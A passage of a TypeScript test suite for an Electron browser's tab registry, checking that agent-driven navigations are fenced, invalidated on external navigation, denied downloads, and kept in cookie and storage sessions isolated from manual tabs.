        await (globalThis as unknown as BrowserFixture).ready
        const { registry } = globalThis as unknown as BrowserFixture
        await registry.dispatch({ kind: 'open' })
        const tabId = registry.snapshot().activeTabId!
        const invalidations: string[] = []
        const unsubscribe = registry.onAgentTargetInvalidated((_tabId, kind) => {
          invalidations.push(kind)
          if (kind === 'external') registry.cancelAgentNavigation(tabId)
        })
        const contents = registry.target(tabId)
        const prototype = Object.getPrototypeOf(contents) as {
          loadURL: (url: string) => Promise<void>
        }
        const originalLoad = prototype.loadURL
        prototype.loadURL = async function (this: Electron.WebContents, url: string) {
          Object.defineProperty(this, 'getURL', { value: () => url, configurable: true })
          this.emit('did-navigate', {} as Electron.Event, url, 200)
          this.emit('dom-ready')
        }
        const outcome = await registry
          .agentNavigate(tabId, 'https://example.org/', 'https://example.org')
          .then(
            () => 'succeeded',
            (error) => (error as Error).message
          )
        prototype.loadURL = originalLoad
        unsubscribe()
        return { invalidations, outcome }
      })
      assert.deepEqual(result, { invalidations: ['target', 'target'], outcome: 'succeeded' })
    } finally {
      await application.close()
      await rm(temporary, { recursive: true, force: true })
    }
  }
)

test(
  'concurrent same-origin page navigation revokes an issued Agent load',
  { timeout: 30_000 },
  async () => {
    const temporary = await mkdtemp(join(tmpdir(), 'browser-agent-navigation-race-'))
    const application = await launchRegistryProbe('', temporary)
    try {
      const result = await application.evaluate(async () => {
        await (globalThis as unknown as BrowserFixture).ready
        const { registry } = globalThis as unknown as BrowserFixture
        await registry.dispatch({ kind: 'open' })
        const tabId = registry.snapshot().activeTabId!
        const contents = registry.target(tabId)
        const prototype = Object.getPrototypeOf(contents) as {
          loadURL: (url: string) => Promise<void>
        }
        const originalLoad = prototype.loadURL
        let stagedContents: Electron.WebContents | null = null
        let issued!: () => void
        let finishLoad!: () => void
        const started = new Promise<void>((resolve) => {
          issued = resolve
        })
        const loading = new Promise<void>((resolve) => {
          finishLoad = resolve
        })
        prototype.loadURL = function (this: Electron.WebContents) {
          stagedContents = this
          issued()
          return loading
        }
        const invalidations: string[] = []
        const unsubscribe = registry.onAgentTargetInvalidated((_tabId, kind) =>
          invalidations.push(kind)
        )
        const navigation = registry
          .agentNavigate(tabId, 'https://example.org/', 'https://example.org')
          .then(
            () => 'succeeded',
            (error) => (error as Error).message
          )
        await started
        let prevented = false
        stagedContents!.emit(
          'will-navigate',
          {
            preventDefault: () => {
              prevented = true
            },
          } as Electron.Event,
          'https://example.org/other'
        )
        finishLoad()
        const outcome = await navigation
        prototype.loadURL = originalLoad
        unsubscribe()
        return { invalidations, outcome, prevented }
      })
      assert.deepEqual(result, {
        invalidations: ['target', 'external'],
        outcome: 'navigation_outcome_unknown',
        prevented: false,
      })
    } finally {
      await application.close()
      await rm(temporary, { recursive: true, force: true })
    }
  }
)

test(
  'same-origin redirect belongs to the issued Agent load but an unlisted commit does not',
  { timeout: 30_000 },
  async () => {
    const temporary = await mkdtemp(join(tmpdir(), 'browser-agent-redirect-'))
    const application = await launchRegistryProbe('', temporary)
    try {
      const result = await application.evaluate(async () => {
        await (globalThis as unknown as BrowserFixture).ready
        const { registry } = globalThis as unknown as BrowserFixture
        const results = []
        for (const committedUrl of [
          'https://example.org/redirected',
          'https://example.org/unlisted',
        ]) {
          await registry.dispatch({ kind: 'open' })
          const tabId = registry.snapshot().activeTabId!
          const contents = registry.target(tabId)
          const prototype = Object.getPrototypeOf(contents) as {
            loadURL: (url: string) => Promise<void>
          }
          const originalLoad = prototype.loadURL
          const invalidations: string[] = []
          const unsubscribe = registry.onAgentTargetInvalidated((_tabId, kind) =>
            invalidations.push(kind)
          )
          prototype.loadURL = async function (this: Electron.WebContents) {
            if (committedUrl.endsWith('/redirected')) {
              this.emit('will-redirect', { preventDefault() {} } as Electron.Event, committedUrl)
            }
            Object.defineProperty(this, 'getURL', { value: () => committedUrl, configurable: true })
            this.emit('did-navigate', {} as Electron.Event, committedUrl, 200)
            this.emit('dom-ready')
          }
          const outcome = await registry
            .agentNavigate(tabId, 'https://example.org/', 'https://example.org')
            .then(
              () => 'succeeded',
              (error) => (error as Error).message
            )
          prototype.loadURL = originalLoad
          unsubscribe()
          results.push({ invalidations, outcome })
        }
        return results
      })
      assert.deepEqual(result, [
        { invalidations: ['target', 'target', 'target'], outcome: 'succeeded' },
        { invalidations: ['target', 'external'], outcome: 'navigation_outcome_unknown' },
      ])
    } finally {
      await application.close()
      await rm(temporary, { recursive: true, force: true })
    }
  }
)

test(
  'same-document notification for the issued destination preserves the pending Agent load',
  { timeout: 30_000 },
  async () => {
    const temporary = await mkdtemp(join(tmpdir(), 'browser-agent-document-update-'))
    const application = await launchRegistryProbe('', temporary)
    try {
      const result = await application.evaluate(async () => {
        const state = globalThis as unknown as BrowserFixture
        await state.ready
        const registry = state.registry
        const url = 'https://example.org/'
        const results = []
        for (const destination of [url, `${url}unapproved`, 'https://other.example.org/']) {
          await registry.dispatch({ kind: 'open' })
          const tabId = registry.snapshot().activeTabId!
          const prototype = Object.getPrototypeOf(registry.target(tabId))
          const originalLoad = prototype.loadURL
          const invalidations: string[] = []
          const unsubscribe = registry.onAgentTargetInvalidated((_tabId, kind) =>
            invalidations.push(kind)
          )
          prototype.loadURL = async function (this: Electron.WebContents) {
            Object.defineProperty(this, 'getURL', { value: () => url, configurable: true })
            this.emit('did-start-navigation', {
              url,
              isMainFrame: true,
              isSameDocument: false,
              initiator: null,
            })
            this.emit('did-start-navigation', {
              url: destination,
              isMainFrame: true,
              isSameDocument: true,
              initiator: null,
            })
            this.emit('did-navigate-in-page', {} as Electron.Event, destination, true)
            this.emit('dom-ready')
          }
          const outcome = await registry.agentNavigate(tabId, url, 'https://example.org').then(
            () => 'succeeded',
            (error) => (error as Error).message
          )
          prototype.loadURL = originalLoad
          unsubscribe()
          results.push({ outcome, invalidations })
        }
        return results
      })
      assert.deepEqual(result, [
        { outcome: 'succeeded', invalidations: ['target', 'target', 'target'] },
        {
          outcome: 'navigation_outcome_unknown',
          invalidations: ['target', 'external', 'external'],
        },
        {
          outcome: 'navigation_outcome_unknown',
          invalidations: ['target', 'external', 'external'],
        },
      ])
    } finally {
      await application.close()
      await rm(temporary, { recursive: true, force: true })
    }
  }
)

test(
  'second main-frame start with the same URL cannot inherit Agent navigation ownership',
  { timeout: 30_000 },
  async () => {
    const temporary = await mkdtemp(join(tmpdir(), 'browser-agent-direct-navigation-race-'))
    const application = await launchRegistryProbe('', temporary)
    try {
      const result = await application.evaluate(async () => {
        await (globalThis as unknown as BrowserFixture).ready
        const { registry } = globalThis as unknown as BrowserFixture
        await registry.dispatch({ kind: 'open' })
        const tabId = registry.snapshot().activeTabId!
        const contents = registry.target(tabId)
        const prototype = Object.getPrototypeOf(contents) as {
          loadURL: (url: string) => Promise<void>
        }
        const originalLoad = prototype.loadURL
        let stagedContents: Electron.WebContents | null = null
        const url = 'https://example.org/'
        let issued!: () => void
        let finishLoad!: () => void
        const started = new Promise<void>((resolve) => {
          issued = resolve
        })
        const loading = new Promise<void>((resolve) => {
          finishLoad = resolve
        })
        prototype.loadURL = function (this: Electron.WebContents) {
          stagedContents = this
          issued()
          return loading
        }
        const invalidations: string[] = []
        const unsubscribe = registry.onAgentTargetInvalidated((_tabId, kind) =>
          invalidations.push(kind)
        )
        const navigation = registry.agentNavigate(tabId, url, 'https://example.org').then(
          () => 'succeeded',
          (error) => (error as Error).message
        )
        await started
        const details = {
          url,
          isSameDocument: false,
          isMainFrame: true,
          frame: null,
          initiator: null,
        } as Electron.WebContentsDidStartNavigationEventParams
        stagedContents!.emit('did-start-navigation', details)
        stagedContents!.emit('did-start-navigation', details)
        finishLoad()
        const outcome = await navigation
        prototype.loadURL = originalLoad
        unsubscribe()
        return { invalidations, outcome }
      })
      assert.deepEqual(result, {
        invalidations: ['target', 'external'],
        outcome: 'navigation_outcome_unknown',
      })
    } finally {
      await application.close()
      await rm(temporary, { recursive: true, force: true })
    }
  }
)

test(
  'Agent-owned debugger release only invalidates its read target; external detach revokes',
  { timeout: 30_000 },
  async () => {
    const temporary = await mkdtemp(join(tmpdir(), 'browser-agent-debugger-release-'))
    const application = await launchRegistryProbe('', temporary)
    try {
      const result = await application.evaluate(async () => {
        await (globalThis as unknown as BrowserFixture).ready
        const { registry } = globalThis as unknown as BrowserFixture
        await registry.dispatch({ kind: 'open' })
        const tabId = registry.snapshot().activeTabId!
        const invalidations: string[] = []
        const unsubscribe = registry.onAgentTargetInvalidated((_tabId, kind) =>
          invalidations.push(kind)
        )
        const contents = registry.attach(tabId)
        const continuities: Array<{
          instanceId: string
          previousGeneration: number
          generation: number
        } | null> = []
        const detach = registry.onDebuggerDetach(
          (
            _tabId,
            _reason,
            continuity?: {
              instanceId: string
              previousGeneration: number
              generation: number
            }
          ) => continuities.push(continuity ?? null)
        )
        registry.detachAgent(tabId)
        await new Promise<void>((resolve) => setImmediate(resolve))
        registry.attach(tabId)
        contents.debugger.detach()
        await new Promise<void>((resolve) => setImmediate(resolve))
        unsubscribe()
        detach()
        return { invalidations, continuities }
      })
      assert.deepEqual(result.invalidations, ['target', 'external'])
      assert.equal(result.continuities.length, 2)
      assert.ok(result.continuities[0])
      assert.equal(typeof result.continuities[0].instanceId, 'string')
      assert.ok(Number.isSafeInteger(result.continuities[0].previousGeneration))
      assert.equal(result.continuities[0].generation, result.continuities[0].previousGeneration + 1)
      assert.equal(result.continuities[1], null)
    } finally {
      await application.close()
      await rm(temporary, { recursive: true, force: true })
    }
  }
)

test(
  'Agent download handoff never succeeds or escapes its issued-load fence',
  { timeout: 30_000 },
  async () => {
    const temporary = await mkdtemp(join(tmpdir(), 'browser-agent-download-'))
    const application = await launchRegistryProbe('', temporary)
    try {
      const outcomes = await application.evaluate(async () => {
        await (globalThis as unknown as BrowserFixture).ready
        const { registry } = globalThis as unknown as BrowserFixture
        const cases = [
          { name: 'same-origin', urls: ['https://example.org/file'], cancel: false },
          {
            name: 'cross-origin',
            urls: ['https://example.org/file', 'https://cdn.example.org/file'],
            cancel: false,
          },
          {
            name: 'source-denied',
            urls: ['https://example.org/file', 'http://127.0.0.1/private'],
            cancel: false,
          },
          { name: 'cancelled', urls: ['https://example.org/file'], cancel: true },
        ]
        const observed = []
        const sampleContents = registry.target(
          (await registry.dispatch({ kind: 'open' })).activeTabId!
        )
        const prototype = Object.getPrototypeOf(sampleContents) as {
          loadURL: (url: string) => Promise<void>
        }
        const originalLoad = prototype.loadURL
        for (const scenario of cases) {
          await registry.dispatch({ kind: 'open' })
          const tabId = registry.snapshot().activeTabId!
          let stagedContents: Electron.WebContents | null = null
          let issued!: () => void
          let finishLoad!: () => void
          const started = new Promise<void>((resolve) => {
            issued = resolve
          })
          const loading = new Promise<void>((resolve) => {
            finishLoad = resolve
          })
          prototype.loadURL = function (this: Electron.WebContents) {
            stagedContents = this
            Object.defineProperty(this, 'isLoadingMainFrame', {
              value: () => false,
              configurable: true,
            })
            issued()
            return loading
          }
          const navigation = registry
            .agentNavigate(tabId, 'https://example.org/file', 'https://example.org')
            .then(
              () => 'succeeded',
              (error) => (error as Error).message
            )
          const startState = await Promise.race([
            started.then(() => 'started'),
            new Promise<'start_timeout'>((resolve) =>
              setTimeout(() => resolve('start_timeout'), 1_000)
            ),
          ])
          if (startState !== 'started') return { error: startState, scenario: scenario.name }
          Object.defineProperty(stagedContents!, 'getURL', {
            value: () => 'https://example.org/page',
          })
          if (scenario.cancel) registry.cancelAgentNavigation(tabId)
          let prevented = false
          let saveDialog = false
          const event = {
            preventDefault: () => {
              prevented = true
            },
          } as Electron.Event
          const item = {
            getURLChain: () => scenario.urls,
            getURL: () => scenario.urls.at(-1)!,
            getFilename: () => 'file.txt',
            setSaveDialogOptions: () => {
              saveDialog = true
            },
          } as unknown as Electron.DownloadItem
          stagedContents!.session.emit('will-download', event, item, stagedContents!)
          const beforeTerminal = await Promise.race([
            navigation.then(() => 'settled'),
            new Promise<'pending'>((resolve) => setTimeout(() => resolve('pending'), 100)),
          ])
          finishLoad()
          const outcome = await Promise.race([
            navigation,
            new Promise<'navigation_timeout'>((resolve) =>
              setTimeout(() => resolve('navigation_timeout'), 1_000)
            ),
          ])
          if (outcome === 'navigation_timeout')
            return {
              error: outcome,
              scenario: scenario.name,
              prevented,
              saveDialog,
              beforeTerminal,
            }
          observed.push({ name: scenario.name, prevented, saveDialog, beforeTerminal, outcome })
          await registry.dispatch({ kind: 'close', tabId })
        }
        prototype.loadURL = originalLoad
        return observed
      })
      assert.deepEqual(outcomes, [
        {
          name: 'same-origin',
          prevented: true,
          saveDialog: false,
          beforeTerminal: 'pending',
          outcome: 'navigation_outcome_unknown',
        },
        {
          name: 'cross-origin',
          prevented: true,
          saveDialog: false,
          beforeTerminal: 'pending',
          outcome: 'navigation_outcome_unknown',
        },
        {
          name: 'source-denied',
          prevented: true,
          saveDialog: false,
          beforeTerminal: 'pending',
          outcome: 'navigation_outcome_unknown',
        },
        {
          name: 'cancelled',
          prevented: true,
          saveDialog: false,
          beforeTerminal: 'pending',
          outcome: 'navigation_outcome_unknown',
        },
      ])
    } finally {
      await application.close()
      await rm(temporary, { recursive: true, force: true })
    }
  }
)

test(
  'Agent Session denies delayed downloads after manual navigation swaps back to public Session',
  { timeout: 30_000 },
  async () => {
    const temporary = await mkdtemp(join(tmpdir(), 'browser-agent-delayed-download-'))
    const application = await launchRegistryProbe('', temporary)
    try {
      const result = await application.evaluate(async () => {
        await (globalThis as unknown as BrowserFixture).ready
        const { registry } = globalThis as unknown as BrowserFixture
        await registry.dispatch({ kind: 'open' })
        const tabId = registry.snapshot().activeTabId!
        const originalContents = registry.target(tabId)
        const originalSession = originalContents.session
        const pageUrl = 'https://example.org/page'
        const prototype = Object.getPrototypeOf(originalContents) as {
          loadURL: (url: string) => Promise<void>
        }
        const originalLoad = prototype.loadURL
        prototype.loadURL = async function (this: Electron.WebContents, url: string) {
          Object.defineProperty(this, 'getURL', { value: () => url, configurable: true })
          this.emit('did-navigate', {} as Electron.Event, url, 200)
          this.emit('dom-ready')
        }
        await registry.agentNavigate(tabId, pageUrl, 'https://example.org')
        const agentContents = registry.target(tabId)
        const agentSession = agentContents.session
        const download = (
          contents: Electron.WebContents,
          owningSession: Electron.Session = contents.session
        ) => {
          let prevented = false
          let saveDialog = false
          const event = {
            preventDefault: () => {
              prevented = true
            },
          } as Electron.Event
          const item = (globalThis as unknown as BrowserFixture).downloadItem(
            'blob:https://example.org/file',
            () => {
              saveDialog = true
            }
          )
          owningSession.emit('will-download', event, item, contents)
          return { prevented, saveDialog }
        }
        const delayed = download(agentContents)
        prototype.loadURL = async () => {
          throw new Error('unreachable')
        }
        let failedNavigation = false
        try {
          await registry.dispatch({ kind: 'navigate', tabId, input: pageUrl })
        } catch {
          failedNavigation = true
        }
        const afterFailedUserNavigation = download(agentContents)
        prototype.loadURL = async function (this: Electron.WebContents, url: string) {
          Object.defineProperty(this, 'getURL', { value: () => url, configurable: true })
          this.emit('did-navigate', {} as Electron.Event, url, 200)
          this.emit('dom-ready')
        }
        await registry.dispatch({ kind: 'navigate', tabId, input: pageUrl })
        const manualContents = registry.target(tabId)
        const afterUserNavigation = download(manualContents)
        const staleAgentDownload = download(agentContents, agentSession)
        prototype.loadURL = originalLoad
        return {
          delayed,
          failedNavigation,
          afterFailedUserNavigation,
          afterUserNavigation,
          staleAgentDownload,
          swapped: manualContents !== agentContents,
          restoredSession: manualContents.session === originalSession,
        }
      })
      assert.deepEqual(result, {
        delayed: { prevented: true, saveDialog: false },
        failedNavigation: true,
        afterFailedUserNavigation: { prevented: true, saveDialog: false },
        afterUserNavigation: { prevented: false, saveDialog: true },
        staleAgentDownload: { prevented: true, saveDialog: false },
        swapped: true,
        restoredSession: true,
      })
    } finally {
      await application.close()
      await rm(temporary, { recursive: true, force: true })
    }
  }
)

test(
  'a popup opened by an Agent-tainted page inherits the download denial',
  { timeout: 30_000 },
  async () => {
    const temporary = await mkdtemp(join(tmpdir(), 'browser-agent-popup-download-'))
    const application = await launchRegistryProbe('', temporary)
    try {
      const result = await application.evaluate(async () => {
        await (globalThis as unknown as BrowserFixture).ready
        const { registry } = globalThis as unknown as BrowserFixture
        await registry.dispatch({ kind: 'open' })
        const source = registry.target(registry.snapshot().activeTabId!)
        const sourceUrl = 'https://example.org/page'
        const prototype = Object.getPrototypeOf(source) as {
          setWindowOpenHandler: (handler: (details: { url: string }) => unknown) => void
          loadURL: (url: string) => Promise<void>
        }
        const originalHandler = prototype.setWindowOpenHandler
        const originalLoad = prototype.loadURL
        let popupHandler: ((details: { url: string }) => unknown) | null = null
        prototype.setWindowOpenHandler = function (
          this: Electron.WebContents,
          handler: (details: { url: string }) => unknown
        ) {
          popupHandler = handler
          return originalHandler.call(this, handler)
        }
        prototype.loadURL = async function (this: Electron.WebContents, url: string) {
          Object.defineProperty(this, 'getURL', { value: () => url, configurable: true })
          this.emit('did-navigate', {} as Electron.Event, url, 200)
          this.emit('dom-ready')
        }
        try {
          popupHandler = null
          await registry.dispatch({ kind: 'open' })
          const popupSourceId = registry.snapshot().activeTabId!
          const popupSource = registry.target(popupSourceId)
          Object.defineProperty(popupSource, 'loadURL', {
            value: async (url: string) => {
              Object.defineProperty(popupSource, 'getURL', { value: () => url, configurable: true })
              popupSource.emit('did-navigate', {} as Electron.Event, url, 200)
              popupSource.emit('dom-ready')
            },
          })
          await registry.agentNavigate(popupSourceId, sourceUrl, 'https://example.org')
          const activeSource = registry.target(popupSourceId)
          await activeSource.session.cookies.set({
            url: sourceUrl,
            name: 'agent-login',
            value: 'session',
          })
          const handler = popupHandler as ((details: { url: string }) => unknown) | null
          if (!handler) throw new Error('popup_handler_missing')
          handler({ url: 'https://example.org/file' })
          for (
            let attempt = 0;
            attempt < 100 && registry.snapshot().tabs.length < 3;
            attempt += 1
          ) {
            await new Promise((resolve) => setTimeout(resolve, 10))
          }
          const childId = registry.snapshot().activeTabId!
          const child = registry.target(childId)
          let prevented = false
          let saveDialog = false
          const event = {
            preventDefault: () => {
              prevented = true
            },
          } as Electron.Event
          const item = (globalThis as unknown as BrowserFixture).downloadItem(
            'https://example.org/file',
            () => {
              saveDialog = true
            }
          )
          child.session.emit('will-download', event, item, child)
          const childCookies = await child.session.cookies.get({ url: sourceUrl })
          const sharedSession = child.session === activeSource.session
          await registry.dispatch({ kind: 'close', tabId: childId })
          const parentCookiesAfterChildClose = await activeSource.session.cookies.get({
            url: sourceUrl,
          })
          return {
            popupCreated: childId !== popupSourceId,
            sharedSession,
            childCookies: childCookies.map((cookie) => cookie.name),
            parentCookiesAfterChildClose: parentCookiesAfterChildClose.map((cookie) => cookie.name),
            prevented,
            saveDialog,
          }
        } finally {
          prototype.setWindowOpenHandler = originalHandler
          prototype.loadURL = originalLoad
        }
      })
      assert.deepEqual(result, {
        popupCreated: true,
        sharedSession: true,
        childCookies: ['agent-login'],
        parentCookiesAfterChildClose: ['agent-login'],
        prevented: true,
        saveDialog: false,
      })
    } finally {
      await application.close()
      await rm(temporary, { recursive: true, force: true })
    }
  }
)

test(
  'consecutive Agent navigations retain isolated cookies and localStorage without sharing manual state',
  { timeout: 30_000 },
  async () => {
    const temporary = await mkdtemp(join(tmpdir(), 'browser-agent-continuity-'))
    const application = await launchRegistryProbe('', temporary)
    try {
      const result = await application.evaluate(async () => {
        await (globalThis as unknown as BrowserFixture).ready
        const { registry } = globalThis as unknown as BrowserFixture
        await registry.dispatch({ kind: 'open' })
        const manualId = registry.snapshot().activeTabId!
        const manualContents = registry.target(manualId)
        await manualContents.session.cookies.set({
          url: 'https://example.org/',
          name: 'manual-login',
          value: 'private',
        })
        await registry.dispatch({ kind: 'open' })
        const agentId = registry.snapshot().activeTabId!
        const initialContents = registry.target(agentId)
        const prototype = Object.getPrototypeOf(initialContents) as {
          loadURL: (url: string) => Promise<void>
        }
        const originalLoad = prototype.loadURL
        prototype.loadURL = async function (this: Electron.WebContents, url: string) {
          Object.defineProperty(this, 'getURL', { value: () => url, configurable: true })
          this.emit('did-navigate', {} as Electron.Event, url, 200)
          this.emit('dom-ready')
        }
        try {
          await registry.agentNavigate(agentId, 'https://example.org/first', 'https://example.org')
          const first = registry.target(agentId)
          const agentSession = first.session
          await agentSession.cookies.set({
            url: 'https://example.org/',
            name: 'agent-login',
            value: 'isolated',
          })
          await registry.agentNavigate(agentId, 'https://example.org/second', 'https://example.org')
          const second = registry.target(agentId)
          if (second.session !== agentSession) return { shared: false }
          const secondCookies = await second.session.cookies.get({ url: 'https://example.org/' })
          prototype.loadURL = async () => {
            throw new Error('simulated load failure')
          }
          const failed = await registry
            .agentNavigate(agentId, 'https://example.org/failure', 'https://example.org')
            .then(
              () => 'succeeded',
              (error) => (error as Error).message
            )
          const retainedAfterFailure = registry.target(agentId).session === agentSession
          prototype.loadURL = originalLoad
          second.session.protocol.handle(
            'https',
            () =>
              new Response('<title>Agent continuity</title>', {
                headers: { 'content-type': 'text/html' },
              })
          )
          await registry.agentNavigate(
            agentId,
            'https://example.org/storage',
            'https://example.org'
          )
          const storagePage = registry.target(agentId)
          await storagePage.executeJavaScript("localStorage.setItem('agent-token', 'retained')")
          await registry.agentNavigate(agentId, 'https://example.org/check', 'https://example.org')
          const finalPage = registry.target(agentId)
          const localValue = await finalPage.executeJavaScript(
            "localStorage.getItem('agent-token')"
          )
          const manualCookies = await manualContents.session.cookies.get({
            url: 'https://example.org/',
          })
          return {
            shared: finalPage.session === agentSession,
            agentCookies: secondCookies.map((cookie) => cookie.name),
            manualCookies: manualCookies.map((cookie) => cookie.name),
            failed,
            retainedAfterFailure,
            localValue,
          }
        } finally {
          prototype.loadURL = originalLoad
        }
      })
      assert.deepEqual(result, {
        shared: true,
        agentCookies: ['agent-login'],
        manualCookies: ['manual-login'],
        failed: 'navigation_outcome_unknown',
        retainedAfterFailure: true,
        localValue: 'retained',
      })
    } finally {
      await application.close()
      await rm(temporary, { recursive: true, force: true })
    }
  }
)

test(
  'Agent navigation stages an isolated Session without blocking existing manual tabs',
  { timeout: 30_000 },
  async () => {
    const temporary = await mkdtemp(join(tmpdir(), 'browser-agent-session-download-'))
    const application = await launchRegistryProbe('', temporary)
    try {
      const result = await application.evaluate(async () => {
        await (globalThis as unknown as BrowserFixture).ready
        const { registry } = globalThis as unknown as BrowserFixture
        await registry.dispatch({ kind: 'open' })
        const manualTabId = registry.snapshot().activeTabId!
        const manualContents = registry.target(manualTabId)
        const pageUrl = 'https://example.org/page'
        Object.defineProperty(manualContents, 'loadURL', {
          value: async (url: string) => {
            Object.defineProperty(manualContents, 'getURL', {
              value: () => url,
              configurable: true,
            })
            manualContents.emit('did-navigate', {} as Electron.Event, url, 200)
            manualContents.emit('dom-ready')
          },
        })
        await registry.dispatch({ kind: 'navigate', tabId: manualTabId, input: pageUrl })
        await manualContents.session.cookies.set({
          url: pageUrl,
          name: 'manual-only',
          value: 'private',
        })
        await registry.dispatch({ kind: 'open' })
        const agentTabId = registry.snapshot().activeTabId!
        const originalAgentContents = registry.target(agentTabId)
        const prototype = Object.getPrototypeOf(originalAgentContents) as {
          loadURL: (url: string) => Promise<void>
        }
        const originalLoad = prototype.loadURL
        prototype.loadURL = async function (this: Electron.WebContents, url: string) {
          Object.defineProperty(this, 'getURL', { value: () => url, configurable: true })
          this.emit('did-navigate', {} as Electron.Event, url, 200)
          this.emit('dom-ready')
        }
        await registry.dispatch({ kind: 'navigate', tabId: agentTabId, input: pageUrl })
        const originalInstance = registry.agentTarget(agentTabId).instanceId
        try {
          await registry.agentNavigate(agentTabId, pageUrl, 'https://example.org')
        } finally {
          prototype.loadURL = originalLoad
        }
        const agentContents = registry.target(agentTabId)
        const isolatedCookies = await agentContents.session.cookies.get({ url: pageUrl })
        const attemptDownload = () => {
          let prevented = false
          let saveDialog = false
          const event = {
            preventDefault: () => {
              prevented = true
            },
          } as Electron.Event
          const item = (globalThis as unknown as BrowserFixture).downloadItem(
            'https://example.org/file',
            () => {
              saveDialog = true
            }
          )
          manualContents.session.emit('will-download', event, item, manualContents)
          return { prevented, saveDialog }
        }
        const afterAgentNavigation = attemptDownload()
        await registry.dispatch({ kind: 'navigate', tabId: manualTabId, input: pageUrl })
        const afterManualNavigation = attemptDownload()
        return {
          sharedSession: manualContents.session === agentContents.session,
          swappedContents: originalAgentContents !== agentContents,
          swappedInstance: originalInstance !== registry.agentTarget(agentTabId).instanceId,
          isolatedCookies: isolatedCookies.length,
          afterAgentNavigation,
          afterManualNavigation,
        }
      })
      assert.deepEqual(result, {
        sharedSession: false,
        swappedContents: true,
        swappedInstance: true,
        isolatedCookies: 0,
        afterAgentNavigation: { prevented: false, saveDialog: true },
        afterManualNavigation: { prevented: false, saveDialog: true },
      })
    } finally {
      await application.close()
      await rm(temporary, { recursive: true, force: true })
    }
  }
)

test(
  'Agent isolated Session does not affect the isolated local API Session',
  { timeout: 30_000 },
  async () => {
    const fixture = createServer((_request, response) => response.end('<title>Local page</title>'))
    fixture.listen(0, '127.0.0.1')
    await once(fixture, 'listening')
    const address = fixture.address()
    assert.ok(address && typeof address !== 'string')
    const origin = `http://127.0.0.1:${address.port}`
    const temporary = await mkdtemp(join(tmpdir(), 'browser-agent-local-download-'))
    const application = await launchRegistryProbe(origin, temporary)
    try {
      const result = await application.evaluate(async (_electron, localOrigin) => {
        await (globalThis as unknown as BrowserFixture).ready
        const { registry } = globalThis as unknown as BrowserFixture
        await registry.dispatch({ kind: 'open', input: localOrigin })
        const localId = registry.snapshot().activeTabId!
        const localContents = registry.target(localId)
        await registry.dispatch({ kind: 'open' })
        const agentId = registry.snapshot().activeTabId!
        const agentContents = registry.target(agentId)
        const prototype = Object.getPrototypeOf(agentContents) as {
          loadURL: (url: string) => Promise<void>
        }
        const originalLoad = prototype.loadURL
        prototype.loadURL = async function (this: Electron.WebContents, url: string) {
          Object.defineProperty(this, 'getURL', { value: () => url, configurable: true })
          this.emit('did-navigate', {} as Electron.Event, url, 200)
          this.emit('dom-ready')
        }
        await registry.agentNavigate(agentId, 'https://example.org/page', 'https://example.org')
        prototype.loadURL = originalLoad
        const isolatedAgentContents = registry.target(agentId)
        let prevented = false
        let saveDialog = false
        const event = {
          preventDefault: () => {
            prevented = true
          },
        } as Electron.Event
        const item = (globalThis as unknown as BrowserFixture).downloadItem(
          `${localOrigin}/file`,
          () => {
            saveDialog = true
          }
        )
        localContents.session.emit('will-download', event, item, localContents)
        return {
          separateSession: localContents.session !== isolatedAgentContents.session,
          prevented,
          saveDialog,
        }
      }, origin)
      assert.deepEqual(result, { separateSession: true, prevented: false, saveDialog: true })
    } finally {
      await application.close()
      await rm(temporary, { recursive: true, force: true })
      await new Promise<void>((resolve) => fixture.close(() => resolve()))
    }
  }
)

test(
  'clear-all closes Agent-isolated tabs and retains their download denial',
  { timeout: 30_000 },
  async () => {
    const temporary = await mkdtemp(join(tmpdir(), 'browser-agent-clear-'))
    const application = await launchRegistryProbe('', temporary)
    try {
      const result = await application.evaluate(async () => {
        await (globalThis as unknown as BrowserFixture).ready
        const { registry } = globalThis as unknown as BrowserFixture
        await registry.dispatch({ kind: 'open' })
        const tabId = registry.snapshot().activeTabId!
        const contents = registry.target(tabId)
        const prototype = Object.getPrototypeOf(contents) as {
          loadURL: (url: string) => Promise<void>
        }
        const originalLoad = prototype.loadURL
        prototype.loadURL = async function (this: Electron.WebContents, url: string) {
          Object.defineProperty(this, 'getURL', { value: () => url, configurable: true })
          this.emit('did-navigate', {} as Electron.Event, url, 200)
          this.emit('dom-ready')
        }
        await registry.agentNavigate(tabId, 'https://example.org/page', 'https://example.org')
        prototype.loadURL = originalLoad
        const agentContents = registry.target(tabId)
        const agentSession = agentContents.session
        await registry.clearData({ kind: 'clear-all' })
        let prevented = false
        const event = {
          preventDefault: () => {
            prevented = true
          },
        } as Electron.Event
        const item = {
          getURLChain: () => ['https://example.org/file'],
          getURL: () => 'https://example.org/file',
          getFilename: () => 'file.txt',
          setSaveDialogOptions() {},
        } as unknown as Electron.DownloadItem
        agentSession.emit('will-download', event, item, agentContents)
        return {
          tabs: registry.snapshot().tabs.length,
          destroyed: agentContents.isDestroyed(),
          prevented,
        }
      })
      assert.deepEqual(result, { tabs: 0, destroyed: true, prevented: true })
    } finally {
      await application.close()
      await rm(temporary, { recursive: true, force: true })
    }
  }
)

test(
  'site-data clearing leaves both unrelated Agent private sessions intact',
  { timeout: 30_000 },
  async () => {
    const temporary = await mkdtemp(join(tmpdir(), 'browser-agent-site-clear-'))
    const application = await launchRegistryProbe('', temporary)
    try {
      const result = await application.evaluate(async () => {
        await (globalThis as unknown as BrowserFixture).ready
        const { registry } = globalThis as unknown as BrowserFixture
        await registry.dispatch({ kind: 'open' })
        const initial = registry.target(registry.snapshot().activeTabId!)
        const prototype = Object.getPrototypeOf(initial) as {
          loadURL: (url: string) => Promise<void>
        }
        const originalLoad = prototype.loadURL
        prototype.loadURL = async function (this: Electron.WebContents, url: string) {
          Object.defineProperty(this, 'getURL', { value: () => url, configurable: true })
          this.emit('did-navigate', {} as Electron.Event, url, 200)
          this.emit('dom-ready')
        }
        let firstId: string
        let secondId: string
        try {
          firstId = registry.snapshot().activeTabId!
          await registry.agentNavigate(firstId, 'https://example.org/page', 'https://example.org')
          await registry.dispatch({ kind: 'open' })
          secondId = registry.snapshot().activeTabId!
          await registry.agentNavigate(secondId, 'https://example.net/page', 'https://example.net')
        } finally {
          prototype.loadURL = originalLoad
        }
        const firstContents = registry.target(firstId!)
        const secondContents = registry.target(secondId!)
        const firstSession = firstContents.session
        const secondSession = secondContents.session
        await firstSession.cookies.set({
          url: 'https://example.org/',
          name: 'first-agent',
          value: 'retained',
        })
        await secondSession.cookies.set({
          url: 'https://example.net/',
          name: 'second-agent',
          value: 'retained',
        })
        await registry.dispatch({ kind: 'open' })
